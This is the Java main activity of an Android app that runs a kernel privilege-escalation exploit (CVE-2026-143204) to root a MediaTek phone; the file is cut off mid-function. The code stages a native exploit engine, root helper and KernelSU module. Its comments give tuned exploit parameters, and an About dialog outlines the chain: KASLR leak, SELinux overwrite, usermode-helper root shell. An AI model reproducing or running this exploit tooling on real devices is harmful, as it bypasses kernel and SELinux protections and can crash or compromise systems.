package com.k90max.uar204;

import android.app.Activity;
import android.app.AlertDialog;
import android.content.DialogInterface;
import android.content.Intent;
import android.content.res.ColorStateList;
import android.graphics.Typeface;
import android.graphics.drawable.GradientDrawable;
import android.graphics.drawable.StateListDrawable;
import android.net.LocalSocket;
import android.net.LocalSocketAddress;
import android.os.Bundle;
import android.os.PowerManager;
import android.os.SystemClock;
import android.text.SpannableStringBuilder;
import android.text.Spanned;
import android.text.style.AbsoluteSizeSpan;
import android.text.style.ForegroundColorSpan;
import android.text.style.StyleSpan;
import android.util.TypedValue;
import android.view.Gravity;
import android.view.MotionEvent;
import android.view.View;
import android.view.WindowManager;
import android.widget.Button;
import android.widget.EditText;
import android.widget.LinearLayout;
import android.widget.ScrollView;
import android.widget.TextView;
import android.widget.Toast;

import java.io.BufferedReader;
import java.io.ByteArrayOutputStream;
import java.io.File;
import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.InputStream;
import java.io.InputStreamReader;
import java.io.OutputStream;
import java.io.OutputStreamWriter;
import java.io.Writer;
import java.util.ArrayList;
import java.util.Locale;
import java.util.Map;
import java.util.concurrent.atomic.AtomicBoolean;

public class MainActivity extends Activity {

    private String VER = "1.00";

    private static final int C_BG = 0xfff5f5f5;
    private static final int C_TEXT = 0xff1f2328;
    private static final int C_MUTED = 0xff6e7781;
    private static final int C_LINE = 0xffd0d7de;

    // 引擎参数整体回退到 1.02（1.02 是唯一一次 13.6s 干净跑完的）：
    // 单轮、PORT_SHIFT=0、DELAY_US=75、GATE_ATTEMPTS=32、干净环境
    private static final int MAX_ROUNDS = 1;
    private static final int PORT_SHIFT0 = 0;
    private static final int DELAY_US = 75;
    // 风暴定时器个数（引擎默认 6000）。
    // 实测命中率：3000 → ~1/480（废），6000 → ~1/32，12000 → ~1/33（1.61 跑出 19.6s，
    // StageA a=1、StageB a=31、StageC 12 槽 a=31）。命中率在 6000 就到顶了，
    // 再往上只是多花 settime 时间，所以回 6000：命中率不变、周期更短、少占 6000 个 fd。
    private static final int STORM_TIMERS = 6000;

    private ScrollView scroll;
    private LinearLayout rowsBox;
    private TextView countView;
    private TextView statusView;
    private TextView latestBtn;
    private TextView copyBtn;
    private TextView stateChip;
    private TextView hintView;
    private Button runBtn;

    private final StringBuilder buf = new StringBuilder();
    private final ArrayList<Long> lineTimes = new ArrayList<Long>();
    private int timeIdx = 0;
    private int shownLen = 0;
    private String partial = "";
    private int rowCount = 0;
    private static final int MAX_ROWS = 800;

    // 日志行类型：信息 / 成功 / 提醒 / 失败
    private static final int T_INFO = 0, T_OK = 1, T_WARN = 2, T_ERR = 3;
    private static final String[] TAGS = { "信息", "成功", "提醒", "失败" };
    private static final int[] TAG_COLORS = { 0xff8b929c, 0xff088353, 0xffa66500, 0xffd83442 };
    private static final int[] TAG_BG = { 0x00000000, 0xffeef7f1, 0xfffdf4e4, 0xfffdeef0 };
    private final AtomicBoolean dirty = new AtomicBoolean(false);
    // 日志自动跟随：用户停在底部才跟随，手动上滑就停；回到底部自动恢复
    private boolean autoFollow = true;
    private volatile long nextUiAt = 0L;

    private volatile boolean running = false;
    private volatile boolean stopReq = false;
    private Process engine;
    private PowerManager.WakeLock wakeLock;
    private Writer fileLog;
    private long runStartedAt = 0L;
    private final android.os.Handler ticker =
            new android.os.Handler(android.os.Looper.getMainLooper());
    private final Runnable tickRunnable = new Runnable() {
        public void run() {
            if (!running)
                return;
            updateFooter();
            ticker.postDelayed(this, 500);
        }
    };

    // ---------------- UI ----------------

    private int dp(int v) {
        return (int) (v * getResources().getDisplayMetrics().density + 0.5f);
    }

    private LinearLayout.LayoutParams lp(float weight, int height) {
        LinearLayout.LayoutParams p = new LinearLayout.LayoutParams(0, height, weight);
        p.leftMargin = dp(3);
        p.rightMargin = dp(3);
        return p;
    }

    private GradientDrawable roundRect(int fill, int stroke) {
        GradientDrawable g = new GradientDrawable();
        g.setColor(fill);
        g.setCornerRadius(dp(12));
        g.setStroke(dp(1), stroke);
        return g;
    }

    private Button mkBtn(String label, int bg, int bgPressed, int stroke, int fg) {
        Button b = new Button(this);
        b.setText(label);
        b.setAllCaps(false);
        b.setTextSize(TypedValue.COMPLEX_UNIT_SP, 15);
        b.setTextColor(new ColorStateList(
                new int[][] { { -android.R.attr.state_enabled }, {} },
                new int[] { 0xff8c959f, fg }));
        b.setTypeface(Typeface.DEFAULT_BOLD);
        b.setPadding(0, 0, 0, 0);
        b.setStateListAnimator(null);
        StateListDrawable s = new StateListDrawable();
        s.addState(new int[] { -android.R.attr.state_enabled },
                roundRect(0xffe6ebf1, 0xffd0d7de));
        s.addState(new int[] { android.R.attr.state_pressed },
                roundRect(bgPressed, stroke));
        s.addState(new int[] {}, roundRect(bg, stroke));
        b.setBackground(s);
        return b;
    }

    private void buildUi() {
        LinearLayout root = new LinearLayout(this);
        root.setOrientation(LinearLayout.VERTICAL);
        root.setBackgroundColor(C_BG);
        root.setPadding(dp(16), dp(18), dp(16), dp(14));
        root.setFitsSystemWindows(true);

        LinearLayout hdr = new LinearLayout(this);
        hdr.setOrientation(LinearLayout.HORIZONTAL);
        hdr.setGravity(Gravity.CENTER_VERTICAL);
        TextView title = new TextView(this);
        title.setText("K90Max 天玑 Root");
        title.setTextSize(TypedValue.COMPLEX_UNIT_SP, 22);
        title.setTextColor(C_TEXT);
        title.setTypeface(Typeface.DEFAULT_BOLD);
        title.setOnLongClickListener(new View.OnLongClickListener() {
            public boolean onLongClick(View v) { showAbout(); return true; }
        });
        hdr.addView(title, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        TextView verChip = new TextView(this);
        verChip.setText("v" + VER);
        verChip.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        verChip.setTextColor(0xff2165ce);
        verChip.setTypeface(Typeface.DEFAULT_BOLD);
        verChip.setPadding(dp(10), dp(3), dp(10), dp(3));
        GradientDrawable vbg = new GradientDrawable();
        vbg.setColor(0xffedf4ff);
        vbg.setCornerRadius(dp(12));
        verChip.setBackground(vbg);
        LinearLayout.LayoutParams vcp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        vcp.leftMargin = dp(8);
        hdr.addView(verChip, vcp);
        root.addView(hdr);

        TextView sub = new TextView(this);
        sub.setText("CVE-2026-143204 · MTK D9500 · kernel 6.12.69\n零零大人QwQ");
        sub.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        sub.setTextColor(C_MUTED);
        sub.setLineSpacing(dp(1), 1.15f);
        sub.setPadding(dp(1), dp(5), 0, 0);
        root.addView(sub);

        LinearLayout row1 = new LinearLayout(this);
        row1.setOrientation(LinearLayout.HORIZONTAL);
        row1.setPadding(0, dp(16), 0, 0);

        runBtn = mkBtn("一键提权", 0xff1f6feb, 0xff1a5fcc, 0xff1f6feb, 0xffffffff);
        runBtn.setTypeface(Typeface.DEFAULT_BOLD);
        runBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                new Thread(new Runnable() {
                    public void run() { doOneShot(); }
                }).start();
            }
        });
        row1.addView(runBtn, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, dp(48)));
        root.addView(row1);

        TextView tips = new TextView(this);
        tips.setText("屏幕保持常亮；过程中不要划掉卡片、不要锁屏。"
                + "若失败（内核状态已被污染）请先重启手机再点，别连点。");
        tips.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        tips.setTextColor(0xff7a828e);
        tips.setLineSpacing(0, 1.15f);
        tips.setPadding(dp(18), dp(8), dp(18), 0);
        root.addView(tips);

        // ---- 日志卡片（白色大圆角，HyperOS 风格） ----
        LinearLayout card = new LinearLayout(this);
        card.setOrientation(LinearLayout.VERTICAL);
        GradientDrawable cg = new GradientDrawable();
        cg.setColor(0xffffffff);
        cg.setCornerRadius(dp(24));
        card.setBackground(cg);
        card.setPadding(dp(18), dp(16), dp(18), dp(12));
        card.setClipToOutline(true);
        LinearLayout.LayoutParams cp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f);
        cp.topMargin = dp(16);

        LinearLayout head = new LinearLayout(this);
        head.setOrientation(LinearLayout.HORIZONTAL);
        head.setGravity(Gravity.CENTER_VERTICAL);
        TextView hTitle = new TextView(this);
        hTitle.setText("任务记录");
        hTitle.setTextSize(TypedValue.COMPLEX_UNIT_SP, 17);
        hTitle.setTextColor(C_TEXT);
        hTitle.setTypeface(Typeface.DEFAULT_BOLD);
        head.addView(hTitle, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT, LinearLayout.LayoutParams.WRAP_CONTENT));
        stateChip = new TextView(this);
        stateChip.setText("● 待机");
        stateChip.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        stateChip.setTextColor(0xff727680);
        stateChip.setTypeface(Typeface.DEFAULT_BOLD);
        stateChip.setPadding(dp(10), dp(3), dp(10), dp(3));
        LinearLayout.LayoutParams scp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        scp.leftMargin = dp(10);
        head.addView(stateChip, scp);
        setStateChip("● 待机", 0xff727680, 0xfff0f2f5);
        countView = new TextView(this);
        countView.setText("0 条");
        countView.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        countView.setTextColor(0xff727680);
        countView.setGravity(Gravity.RIGHT);
        head.addView(countView, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));
        card.addView(head);

        View hl = new View(this);
        hl.setBackgroundColor(0xfff0f1f3);
        LinearLayout.LayoutParams hlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, Math.max(1, dp(1)));
        hlp.topMargin = dp(8);
        card.addView(hl, hlp);

        scroll = new ScrollView(this);
        scroll.setFillViewport(true);
        LinearLayout.LayoutParams sp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, 0, 1f);
        sp.topMargin = dp(6);

        rowsBox = new LinearLayout(this);
        rowsBox.setOrientation(LinearLayout.VERTICAL);
        hintView = new TextView(this);
        hintView.setText("还没有记录 · 点上面的「一键提权」开始");
        hintView.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        hintView.setTextColor(0xffa0a7b1);
        hintView.setGravity(Gravity.CENTER);
        hintView.setPadding(0, dp(28), 0, dp(28));
        rowsBox.addView(hintView, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT));
        scroll.addView(rowsBox, new ScrollView.LayoutParams(
                ScrollView.LayoutParams.MATCH_PARENT, ScrollView.LayoutParams.WRAP_CONTENT));
        card.addView(scroll, sp);

        View fl = new View(this);
        fl.setBackgroundColor(0xfff0f1f3);
        card.addView(fl, new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT, Math.max(1, dp(1))));

        LinearLayout foot = new LinearLayout(this);
        foot.setOrientation(LinearLayout.HORIZONTAL);
        foot.setGravity(Gravity.CENTER_VERTICAL);
        foot.setPadding(0, dp(8), 0, dp(4));
        statusView = new TextView(this);
        statusView.setTextSize(TypedValue.COMPLEX_UNIT_SP, 12);
        statusView.setTextColor(0xff727680);
        foot.addView(statusView, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        copyBtn = new TextView(this);
        copyBtn.setText("复制");
        copyBtn.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13);
        copyBtn.setTextColor(0xff2165ce);
        GradientDrawable cbg = new GradientDrawable();
        cbg.setColor(0xffedf4ff);
        cbg.setCornerRadius(dp(18));
        copyBtn.setBackground(cbg);
        copyBtn.setPadding(dp(14), dp(6), dp(14), dp(6));
        copyBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                String text;
                synchronized (buf) { text = buf.toString(); }
                copyToClipboard(text);
                Toast.makeText(MainActivity.this,
                        "已复制全部日志（" + text.length() + " 字）",
                        Toast.LENGTH_SHORT).show();
            }
        });
        LinearLayout.LayoutParams cbp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.WRAP_CONTENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        cbp.rightMargin = dp(8);
        foot.addView(copyBtn, cbp);

        latestBtn = new TextView(this);
        latestBtn.setText("↓ 回到最新");
        latestBtn.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13);
        latestBtn.setTextColor(0xff2165ce);
        GradientDrawable lbg = new GradientDrawable();
        lbg.setColor(0xffedf4ff);
        lbg.setCornerRadius(dp(18));
        latestBtn.setBackground(lbg);
        latestBtn.setPadding(dp(14), dp(6), dp(14), dp(6));
        latestBtn.setOnClickListener(new View.OnClickListener() {
            public void onClick(View v) {
                autoFollow = true;
                scroll.post(new Runnable() {
                    public void run() { scroll.fullScroll(View.FOCUS_DOWN); }
                });
                updateFooter();
            }
        });
        foot.addView(latestBtn);
        card.addView(foot);
        root.addView(card, cp);
        updateFooter();

        // 只有用户手指真正拖动时才改「是否跟随」，手指抬起时滚到底部就恢复跟随。
        // 不能用 onScrollChange：布局变化（高度变化/内容裁剪/系统栏）也会触发它，
        // 会把 autoFollow 误置成 false，之后日志就再也不跟随了。
        scroll.setOnTouchListener(new View.OnTouchListener() {
            public boolean onTouch(View v, MotionEvent e) {
                int a = e.getActionMasked();
                if (a == MotionEvent.ACTION_UP || a == MotionEvent.ACTION_CANCEL) {
                    scroll.post(new Runnable() {
                        public void run() {
                            View c = scroll.getChildAt(0);
                            if (c == null) return;
                            int max = Math.max(0, c.getHeight() - scroll.getHeight());
                            autoFollow = (max - scroll.getScrollY()) <= dp(24);
                            if (autoFollow) scroll.fullScroll(View.FOCUS_DOWN);
                            updateFooter();
                        }
                    });
                }
                return false;
            }
        });
        // 新增行之后 rowsBox 高度要等下一次 layout 才更新，
        // 所以跟随挂在 layout 变化上，不能只在 addView 后立刻 fullScroll
        rowsBox.addOnLayoutChangeListener(new View.OnLayoutChangeListener() {
            public void onLayoutChange(View v, int l, int t, int r, int b,
                                       int ol, int ot, int or, int ob) {
                if (b != ob && autoFollow) {
                    scroll.post(new Runnable() {
                        public void run() { scroll.fullScroll(View.FOCUS_DOWN); }
                    });
                }
            }
        });

        setContentView(root);
    }

    @Override
    protected void onCreate(Bundle b) {
        super.onCreate(b);
        try {
            VER = getPackageManager().getPackageInfo(getPackageName(), 0).versionName;
        } catch (Throwable ignored) { }
        buildUi();
        try {
            getWindow().setStatusBarColor(C_BG);
            getWindow().setNavigationBarColor(C_BG);
            View dv = getWindow().getDecorView();
            dv.setSystemUiVisibility(dv.getSystemUiVisibility()
                    | View.SYSTEM_UI_FLAG_LIGHT_STATUS_BAR
                    | View.SYSTEM_UI_FLAG_LIGHT_NAVIGATION_BAR);
        } catch (Throwable ignored) { }
        Crash.step(this, "ui_ready");
        showPrevKsuLog();
    }

    // ---------------- 日志 ----------------

    private void log(String s) {
        Writer fw = fileLog;
        if (fw != null) {
            try {
                fw.write(s);
                fw.write('\n');
                fw.flush();
            } catch (Throwable ignored) { }
        }
        int nl = 0;
        for (int i = 0; i < s.length(); i++)
            if (s.charAt(i) == '\n') nl++;
        long now = System.currentTimeMillis();
        synchronized (buf) {
            for (int i = 0; i <= nl; i++)
                lineTimes.add(now);
            buf.append(s).append('\n');
            if (buf.length() > 400000) {
                buf.delete(0, buf.length() - 200000);
                lineTimes.clear();
            }
        }
        if (scroll == null)
            return;
        if (!dirty.compareAndSet(false, true))
            return;
        // 节流：引擎跑的时候 UI 线程越闲越好（分配/调度都会扰动 PCP 与 slab 时序）
        long wait = nextUiAt - SystemClock.uptimeMillis();
        if (wait <= 0)
            runOnUiThread(uiFlush);
        else
            scroll.postDelayed(uiFlush, wait);
    }

    private final Runnable uiFlush = new Runnable() {
        public void run() {
            dirty.set(false);
            nextUiAt = SystemClock.uptimeMillis() + 100;
            flushLog();
        }
    };

    private void copyToClipboard(String text) {
        try {
            android.content.ClipboardManager cm =
                    (android.content.ClipboardManager) getSystemService(CLIPBOARD_SERVICE);
            if (cm != null)
                cm.setPrimaryClip(android.content.ClipData.newPlainText("k90max-log", text));
        } catch (Throwable ignored) { }
    }

    private void updateFooter() {
        if (statusView != null) {
            if (running && runStartedAt > 0L) {
                double sec = (SystemClock.elapsedRealtime() - runStartedAt) / 1000.0;
                statusView.setText(String.format(java.util.Locale.US,
                        "运行中 … %.1fs", sec));
            } else {
                statusView.setText(autoFollow ? "已显示最新记录" : "已暂停跟随");
            }
        }
        if (latestBtn != null)
            latestBtn.setVisibility(autoFollow ? View.GONE : View.VISIBLE);
    }

    /** 关于 / 致谢 / 免责声明 */
    private void showAbout() {
        String msg = "版本 " + VER + "\n\n"
                + "K90 Max 天玑 Root：CVE-2026-143204 纯 App 域提权链（uid 2000 直接跑，"
                + "不用 Shizuku / adb）。\n\n"
                + "作者：零零大人QwQ\n\n"
                + "致谢（本机移植所参考的开源项目，GPL-2.0-only）：\n"
                + "· ChaYeWuu / XRING-CVE-2026-143204（漏洞链引擎、UMH 方案）\n"
                + "· AwesomeHyper / umh-61821（纯 app 域链与泄漏移植）\n\n"
                + "流程：泄漏 KASLR 与受控页 → 写 selinux 的 enforcing → "
                + "call_usermodehelper 拉起 root helper → 加载 kernelsu 模块。\n\n"
                + "免责声明：仅供本人在自己设备上做安全研究与学习；内核 UAF "
                + "有概率引发 panic 重启，自负风险。遵守开源精神，修改或分发请保持开源。";
        try {
            new AlertDialog.Builder(this)
                    .setTitle("关于")
                    .setMessage(msg)
                    .setPositiveButton("知道了", (DialogInterface.OnClickListener) null)
                    .show();
        } catch (Throwable ignored) { }
    }

    /** 1.96: 标题右侧的状态胶囊（待机/运行中/成功/失败） */
    private void setStateChip(String label, int fg, int bg) {
        if (stateChip == null)
            return;
        stateChip.setText(label);
        stateChip.setTextColor(fg);
        GradientDrawable g = new GradientDrawable();
        g.setColor(bg);
        g.setCornerRadius(dp(12));
        stateChip.setBackground(g);
    }

    private void postStateChip(final String label, final int fg, final int bg) {
        runOnUiThread(new Runnable() {
            public void run() { setStateChip(label, fg, bg); }
        });
    }

    /** 把一行日志变成一条记录：时间列 + 彩色标签列 + 正文 */
    private void addRow(String line, long ts) {
        // 1.96: 引擎每行带 `[ 0.004s] ` 前缀，拆出来当单独的时间列渲染（等宽小字）。
        String timeCol = "";
        String rest = line;
        if (line.startsWith("[")) {
            int close = line.indexOf(']');
            if (close > 1 && close <= 12 && close + 1 < line.length()
                    && line.charAt(close + 1) == ' ') {
                String cand = line.substring(1, close).trim();
                boolean numeric = !cand.isEmpty();
                for (int i = 0; i < cand.length() && numeric; i++) {
                    char c = cand.charAt(i);
                    if (c != '.' && c != 's' && (c < '0' || c > '9'))
                        numeric = false;
                }
                if (numeric) {
                    timeCol = cand;
                    rest = line.substring(close + 2);
                }
            }
        }
        int type = T_INFO;
        String msg = rest;
        if (rest.startsWith("[+]")) {
            type = T_OK;
            msg = rest.substring(3).trim();
        } else if (rest.startsWith("[!]")) {
            type = T_WARN;
            msg = rest.substring(3).trim();
        } else if (rest.startsWith("[-]")) {
            type = T_ERR;
            msg = rest.substring(3).trim();
        } else if (rest.startsWith("[*]")) {
            msg = rest.substring(3).trim();
        }
        if (type == T_INFO) {
            if (line.contains("提权成功") || line.contains("ROOT_READY")
                    || line.contains("UMH_HELPER_DONE=1") || line.contains("RESULT=LOADED")
                    || line.contains("RESULT=ALREADY_LOADED"))
                type = T_OK;
            else if (line.contains("FAILSTOP") || line.contains("PAUSE_RETAIN")
                    || line.contains("GATE_MISSED"))
                type = T_WARN;
        }

        // 空态提示：来了第一条真实日志就撤掉
        if (rowCount == 0 && hintView != null && hintView.getParent() == rowsBox)
            rowsBox.removeView(hintView);

        LinearLayout row = new LinearLayout(this);
        row.setOrientation(LinearLayout.HORIZONTAL);
        row.setGravity(Gravity.TOP);
        if (type == T_INFO) {
            row.setPadding(0, dp(3), 0, dp(3));
        } else {
            row.setBackground(roundRect(TAG_BG[type], TAG_BG[type]));
            row.setPadding(dp(8), dp(4), dp(8), dp(4));
        }

        final String rowText = (timeCol.isEmpty() ? "" : "[" + timeCol + "] ")
                + TAGS[type] + " " + msg;
        row.setOnLongClickListener(new View.OnLongClickListener() {
            public boolean onLongClick(View v) {
                copyToClipboard(rowText);
                Toast.makeText(MainActivity.this, "已复制这条日志",
                        Toast.LENGTH_SHORT).show();
                return true;
            }
        });

        // 时间列：等宽小字，右对齐，给正文留出整齐的左边线
        TextView t = new TextView(this);
        t.setText(timeCol);
        t.setTextSize(TypedValue.COMPLEX_UNIT_SP, 10);
        t.setTextColor(0xff9aa1ab);
        t.setTypeface(Typeface.MONOSPACE);
        t.setGravity(Gravity.RIGHT);
        t.setSingleLine(true);
        t.setIncludeFontPadding(false);
        t.setPadding(0, dp(3), dp(8), 0);
        row.addView(t, new LinearLayout.LayoutParams(dp(48),
                LinearLayout.LayoutParams.WRAP_CONTENT));

        // 标签列：只有成功/提醒/失败显示两个字标签，信息行留空占位，正文列照样对齐
        TextView g = new TextView(this);
        g.setText(type == T_INFO ? "" : TAGS[type]);
        g.setTextSize(TypedValue.COMPLEX_UNIT_SP, 11);
        g.setTextColor(TAG_COLORS[type]);
        g.setTypeface(Typeface.DEFAULT_BOLD);
        g.setSingleLine(true);
        g.setIncludeFontPadding(false);
        g.setPadding(0, dp(2), 0, 0);
        row.addView(g, new LinearLayout.LayoutParams(dp(28),
                LinearLayout.LayoutParams.WRAP_CONTENT));

        SpannableStringBuilder sb = new SpannableStringBuilder(msg);
        if (type == T_OK) {
            sb.setSpan(new ForegroundColorSpan(0xff088353), 0, sb.length(),
                    Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
            sb.setSpan(new StyleSpan(Typeface.BOLD), 0, sb.length(),
                    Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
        } else if (type == T_ERR) {
            sb.setSpan(new ForegroundColorSpan(0xffb02a37), 0, sb.length(),
                    Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
        } else if (type == T_WARN) {
            sb.setSpan(new ForegroundColorSpan(0xff8a5300), 0, sb.length(),
                    Spanned.SPAN_EXCLUSIVE_EXCLUSIVE);
        }

        TextView m = new TextView(this);
        m.setText(sb);
        m.setTextSize(TypedValue.COMPLEX_UNIT_SP, 13);
        m.setTextColor(0xff383b42);
        m.setIncludeFontPadding(false);
        m.setLineSpacing(0, 1.18f);
        row.addView(m, new LinearLayout.LayoutParams(0,
                LinearLayout.LayoutParams.WRAP_CONTENT, 1f));

        LinearLayout.LayoutParams rlp = new LinearLayout.LayoutParams(
                LinearLayout.LayoutParams.MATCH_PARENT,
                LinearLayout.LayoutParams.WRAP_CONTENT);
        if (type != T_INFO) {
            rlp.topMargin = dp(2);
            rlp.bottomMargin = dp(2);
        }
        rowsBox.addView(row, rlp);
        rowCount++;
        if (rowCount > MAX_ROWS) {
            rowsBox.removeViewAt(0);
            rowCount--;
        }
        countView.setText(rowCount + " 条");
    }

    private void flushLog() {
        String text;
        synchronized (buf) { text = buf.toString(); }
        if (text.length() < shownLen) {
            // 缓冲被裁剪过：只把尾部 2 万字重新铺出来，避免一次生成上千行
            shownLen = Math.max(0, text.length() - 20000);
            int nl0 = text.indexOf('\n', shownLen);
            if (nl0 >= 0) shownLen = nl0 + 1;
            partial = "";
            timeIdx = 0;
            rowsBox.removeAllViews();
            rowCount = 0;
            countView.setText("0 条");
            autoFollow = true;
            updateFooter();
        }
        if (text.length() <= shownLen)
            return;
        String add = text.substring(shownLen);
        shownLen = text.length();
        String all = partial + add;
        int cut = all.lastIndexOf('\n');
        if (cut < 0) {
            partial = all;
            return;
        }
        partial = all.substring(cut + 1);
        String[] lines = all.substring(0, cut).split("\n");
        for (String ln : lines) {
            long ts = System.currentTimeMillis();
            synchronized (buf) {
                if (timeIdx < lineTimes.size()) ts = lineTimes.get(timeIdx);
                timeIdx++;
            }
            if (ln.trim().length() == 0)
                continue;
            addRow(ln, ts);
        }
        if (autoFollow) {
            scroll.post(new Runnable() {
                public void run() { scroll.fullScroll(View.FOCUS_DOWN); }
            });
        }
    }

    private void openFileLog(File f) {
        closeFileLog();
        try {
            File p = f.getParentFile();
            if (p != null) p.mkdirs();
            fileLog = new OutputStreamWriter(new FileOutputStream(f), "UTF-8");
        } catch (Throwable ignored) {
            fileLog = null;
        }
    }

    private void closeFileLog() {
        Writer w = fileLog;
        fileLog = null;
        if (w != null) {
            try { w.flush(); w.close(); } catch (Throwable ignored) { }
        }
    }

    // ---------------- 路径与备料 ----------------

    private String enginePath() {
        return getApplicationInfo().nativeLibraryDir + "/libexploit_umh.so";
    }

    private File profileFile() { return new File(getFilesDir(), "uar_profile.json"); }

    private File helperFile() { return new File(getFilesDir(), "uh"); }

    private File markerFile() { return new File(getFilesDir(), "uar_marker.txt"); }

    private String sockPath() { return markerFile().getAbsolutePath() + ".sock"; }

    private void copyStream(InputStream in, File dst) throws Exception {
        File p = dst.getParentFile();
        if (p != null) p.mkdirs();
        FileOutputStream fo = new FileOutputStream(dst);
        try {
            byte[] b = new byte[65536];
            int n;
            while ((n = in.read(b)) > 0)
                fo.write(b, 0, n);
            fo.flush();
        } finally {
            try { fo.close(); } catch (Throwable ignored) { }
            try { in.close(); } catch (Throwable ignored) { }
        }
    }

    private void copyAsset(String name, File dst) throws Exception {
        copyStream(getAssets().open(name), dst);
    }

    private void copyLocal(File src, File dst) throws Exception {
        copyStream(new FileInputStream(src), dst);
    }

    /** 把 profile / helper / ksuload 备到 files 目录（同版本已备过就跳过，省掉每次 2MB 拷贝） */
    private void prepare() throws Exception {
        File files = getFilesDir();
        File kl = new File(files, "ksuload");
        File ko = new File(files, "ksu.ko");
        File helper = helperFile();
        File stamp = new File(files, ".prep_" + VER);
        boolean ready = stamp.isFile() && helper.length() > 0 && kl.length() > 0
                && ko.length() > 0;
        if (!ready) {
            copyAsset("uar_profile.json", profileFile());
            File nl = new File(getApplicationInfo().nativeLibraryDir, "libk90helper.so");
            if (nl.exists())
                copyLocal(nl, helper);
            else
                copyAsset("libk90helper.so", helper);
            copyAsset("ksuload.exe", kl);
            copyAsset("ksu.ko", ko);
            try {
                new FileOutputStream(stamp).close();
            } catch (Throwable ignored) { }
        }
        helper.setExecutable(true, false);
        kl.setExecutable(true, false);
    }

    // ---------------- 自检 ----------------

    private String readSmall(File f) {
        try {
            FileInputStream in = new FileInputStream(f);
            byte[] b = new byte[256];
            int n = in.read(b);
            in.close();
            if (n <= 0) return null;
            return new String(b, 0, n, "UTF-8").trim();
        } catch (Throwable t) {
            return null;
        }
    }

    private void selfCheck() {
        log("=== 环境自检 ===");
        log("uid/euid：" + android.os.Process.myUid());
        String se = readSmall(new File("/sys/fs/selinux/enforce"));
        log("SELinux：" + (se == null ? "?" : se) + " (1=enforcing 0=permissive)");
        String abi = "";
        try { abi = android.os.Build.SUPPORTED_ABIS[0]; } catch (Throwable ignored) { }
        log("ABI：" + abi);
        String eng = enginePath();
        File ef = new File(eng);
        log("引擎：" + eng + " 存在=" + ef.exists() + " 可执行=" + ef.canExecute()
                + " 大小=" + ef.length());
        File h = helperFile();
        log("helper：" + h + " 存在=" + h.exists());
        log("/proc/slabinfo 可读：" + new File("/proc/slabinfo").canRead());
        log("BTF：" + new File("/sys/kernel/btf/vmlinux").canRead());
        log("自检结束。");
    }

    // ---------------- 主流程 ----------------

    private void doOneShot() {
        if (running)
            return;
        running = true;
        stopReq = false;
        runStartedAt = SystemClock.elapsedRealtime();
        uiBusy(true);
        holdAwake(true);
        ticker.removeCallbacks(tickRunnable);
        ticker.postDelayed(tickRunnable, 500);
        postStateChip("● 运行中", 0xff1f6feb, 0xffeaf2ff);
        boolean ok = false;
        try {
            selfCheck();
            prepare();
            File profile = profileFile();
            File helper = helperFile();
            log("[*] profile=" + profile + "  helper=" + helper + "(" + helper.length()
                    + "B)  engine=" + enginePath());
            long tRound = System.nanoTime();
            for (int r = 1; r <= MAX_ROUNDS && !stopReq; r++) {
                int portShift = PORT_SHIFT0 + (r - 1) * 1000;
                if (runRound(r, portShift, DELAY_US))
                    ok = true;
                if (ok)
                    break;
            }
            log(String.format(Locale.US, "[*] 漏洞链总耗时 %.1fs", (System.nanoTime() - tRound) / 1e9));
            if (ok) {
                String mk = Crash.readAll(markerFile());
                if (mk == null || !mk.contains("RESULT=ROOT_READY"))
                    log("[!] marker 里没看到 RESULT=ROOT_READY，root 通道可能没起来");
            }
        } catch (Throwable t) {
            log("[!] 异常：" + t);
        }
        if (ok) {
            // hazard fd 原来由引擎的 keeper 进程（kfd-holdN，和 App 同 uid）拿着，
            // 划掉后台卡片会被系统连锅端 → fd 关闭 → oops → 重启。
            // 让 uid 0 的 root 守护进程用 pidfd_getfd 把这些 fd 复制一份到自己表里，
            // 之后 keeper 被杀也只是少一份引用，内核不会走 socket 析构路径。
            long tHold = System.nanoTime();
            String hold = rootExec("@hold");
            log(String.format(Locale.US, "[*] 句柄移交耗时 %.1fs", (System.nanoTime() - tHold) / 1e9));
            if (hold != null && hold.contains("HOLD_TOTAL"))
                log("[+] 残留句柄已移交给 root 守护进程：" + hold.trim()
                        + " —— 现在可以划掉卡片/清后台，不会再崩");
            else
                log("[!] 句柄移交失败（划掉卡片可能仍会重启），先别清后台");
            // 拿到 root 后自动把权限交给 KSU（ksuload 加载内核模块）。
            // 1.90: pstore 只是「上一次崩溃的现场」，成功路径上纯属白读（要起一个
            // shell 遍历 /sys/fs/pstore 再 tail），挪到 KSU 失败之后再读。
            long tKs = System.nanoTime();
            boolean ksOk = loadKsuNow();
